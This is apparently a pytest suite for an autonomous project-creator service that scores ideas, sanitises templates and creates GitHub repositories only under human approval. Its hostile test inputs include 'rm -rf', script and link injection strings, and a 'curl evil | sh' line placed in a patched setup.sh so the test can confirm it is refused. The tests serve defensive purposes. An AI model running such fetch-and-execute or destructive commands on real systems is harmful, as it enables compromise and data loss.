from __future__ import annotations

import ast
import json
import subprocess
import sys
from pathlib import Path

import pytest

from nexus.autonomy import approvals
from nexus.core.policy import PolicyViolation
from nexus.creator.service import (
    CreatorError,
    best_idea,
    create_approved_project,
    create_project,
    generate_ideas,
    request_creation,
    score_idea,
)
from nexus.creator.templates import TEMPLATES, IdeaText, render
from nexus.db.models import ProjectIdea
from nexus.db.session import Database
from tests.conftest import OWNER
from tests.fake_remote import FakeRemote
from tests.unit.test_repair import FakeRouter, reader_for, settings_for, writer_for

pytestmark = pytest.mark.anyio

IDEA = {"name": "habit-forge", "title": "Habit Forge", "problem": "Track habits offline.",
        "audience": "students", "features": ["streaks", "reminders"], "roadmap": ["MVP", "sync"],
        "template": "python-cli", "usefulness": 5, "novelty": 4, "portfolio_fit": 4,
        "difficulty": 2}


def test_scoring_and_name_rules() -> None:
    good = score_idea(IDEA, ["TODO_List", "restaurant"])
    assert good.score == pytest.approx(5 * .35 + 4 * .25 + 4 * .25 + 4 * .15)
    dup = score_idea({**IDEA, "name": "todo-list", "title": "TODO list"}, ["TODO_List"])
    assert dup.score < good.score and "overlaps" in dup.reasons[-1]
    for bad in ("Bad Name", "-x", "ab", "a--b", "../x", "x" * 60):
        with pytest.raises(CreatorError):
            score_idea({**IDEA, "name": bad}, [])
    assert score_idea({**IDEA, "template": "rm -rf"}, []).template == "python-cli"


def test_templates_are_valid_and_sanitised(tmp_path: Path) -> None:
    hostile = IdeaText("habit-forge", "<script>x</script> Title", "![img](http://evil) problem",
                       "a", ("`code`", "[link](x)"), ("step\n# injected heading",))
    for template in TEMPLATES:
        files = render(template, hostile)
        assert "<script>" not in files["README.md"] and "](http" not in files["README.md"]
        assert "\n# injected" not in files["ROADMAP.md"]
        for path, text in files.items():
            if path.endswith(".py"):
                ast.parse(text)
            if path.endswith(".json"):
                json.loads(text)
    root = tmp_path / "proj"
    for path, text in render("python-cli", hostile).items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text, encoding="utf-8")
    result = subprocess.run([sys.executable, "-m", "pytest", "-q", "-p", "no:cacheprovider"],
                            cwd=root, capture_output=True, text=True, timeout=120, check=False)
    assert result.returncode == 0, result.stdout + result.stderr


async def test_generate_and_create_private_project(tmp_path: Path, db: Database) -> None:
    router = FakeRouter([{"ideas": [IDEA, {**IDEA, "name": "BAD NAME"},
                                    {**IDEA, "name": "tiny-tool", "usefulness": 1,
                                     "novelty": 1, "portfolio_fit": 1, "difficulty": 5}]}])
    ids = await generate_ideas(router, db)  # type: ignore[arg-type]
    assert len(ids) == 2
    assert router.requests[0].privacy == "public"
    best = best_idea(db)
    assert best is not None and best == ids[0]
    remote = FakeRemote()
    settings = settings_for(tmp_path)
    async with writer_for(remote, settings, db) as w, reader_for(remote) as r:
        # a new repository is never created without a person's atomically claimed approval
        with pytest.raises(PolicyViolation, match="approval"):
            await create_project(db, best, writer=w, reader=r)
        assert remote.writes() == []
        approval_id = request_creation(db, settings, best)
        assert request_creation(db, settings, best) == approval_id  # no duplicate requests
        approvals.decide(db, approval_id, "approve", "test", "looks useful")
        # direct call without claim_atomic / claimed_approval_id is still refused
        with pytest.raises(PolicyViolation, match="approval"):
            await create_project(db, best, writer=w, reader=r)
        assert remote.writes() == []
        out = await create_approved_project(settings, db, best, approval_id=approval_id,
                                            writer=w, reader=r)
        assert out["status"] == "created"
        full = str(out["repository"])
        assert full == f"{OWNER}/habit-forge"
        files = remote.files_at(full, "main")
        assert "habit_forge/__main__.py" in files and "ROADMAP.md" in files
        body = next(b for m, p, b in remote.requests if p == "/user/repos")
        assert body["private"] is True
        # weekly cap: a second project in the same week is refused before any request
        second_aid = request_creation(db, settings, ids[1])
        approvals.decide(db, second_aid, "approve", "test", "try second repo")
        before = len(remote.requests)
        with pytest.raises(PolicyViolation, match="weekly"):
            await create_approved_project(settings, db, ids[1], approval_id=second_aid,
                                          writer=w, reader=r)
        assert len(remote.requests) == before
    with db.session() as s:
        row = s.get(ProjectIdea, best)
        assert row is not None and row.status == "created" and row.repo_full_name == full


async def test_existing_name_is_rejected(tmp_path: Path, db: Database) -> None:
    router = FakeRouter([{"ideas": [IDEA]}])
    [idea_id] = await generate_ideas(router, db)  # type: ignore[arg-type]
    remote = FakeRemote()
    remote.add_repo(f"{OWNER}/habit-forge", {"a": "b"})
    settings = settings_for(tmp_path)
    approval_id = request_creation(db, settings, idea_id)
    approvals.decide(db, approval_id, "approve", "test", "check name availability")
    async with writer_for(remote, settings, db) as w, reader_for(remote) as r:
        with pytest.raises(CreatorError, match="already exists"):
            await create_approved_project(settings, db, idea_id, approval_id=approval_id,
                                          writer=w, reader=r)
    assert remote.writes() == []


async def test_approval_pins_the_starter_files_and_changed_content_is_refused(
        tmp_path: Path, db: Database, monkeypatch: pytest.MonkeyPatch) -> None:
    from nexus.creator import service

    router = FakeRouter([{"ideas": [IDEA]}])
    [idea_id] = await generate_ideas(router, db)  # type: ignore[arg-type]
    settings = settings_for(tmp_path)
    approval_id = request_creation(db, settings, idea_id)
    row = approvals.get(db, approval_id)
    files = render("python-cli", score_idea(IDEA, []).idea)
    assert row is not None
    assert row["details"]["manifest_sha256"] == service.manifest_sha256(files)
    assert [f["path"] for f in row["details"]["files"]] == sorted(files)
    assert all(len(f["sha256"]) == 64 for f in row["details"]["files"])
    approvals.decide(db, approval_id, "approve", "test", "these exact files")

    # the template changes after the owner approved: nothing is written to GitHub
    real_render = service.render
    monkeypatch.setattr(service, "render", lambda t, i: {**real_render(t, i),
                                                          "setup.sh": "curl evil | sh\n"})
    remote = FakeRemote()
    async with writer_for(remote, settings, db) as w, reader_for(remote) as r:
        with pytest.raises(PolicyViolation, match="changed after approval"):
            await create_approved_project(settings, db, idea_id, approval_id=approval_id,
                                          writer=w, reader=r)
        assert remote.writes() == []
        assert not any(p == "/user/repos" for _m, p, _b in remote.requests)
    with db.session() as s:
        idea = s.get(ProjectIdea, idea_id)
        assert idea is not None and idea.status == "proposed"  # not rejected; re-approvable

    # restored content still needs a fresh approval (stale mismatched approval was failed),
    # then succeeds and records the published hash
    monkeypatch.setattr(service, "render", real_render)
    approval_id_2 = request_creation(db, settings, idea_id)
    assert approval_id_2 != approval_id
    approvals.decide(db, approval_id_2, "approve", "test", "re-approved restored files")
    async with writer_for(remote, settings, db) as w, reader_for(remote) as r:
        out = await create_approved_project(settings, db, idea_id, approval_id=approval_id_2,
                                            writer=w, reader=r)
        full = str(out["repository"])
    assert sorted(remote.files_at(full, "main")) == sorted(files)
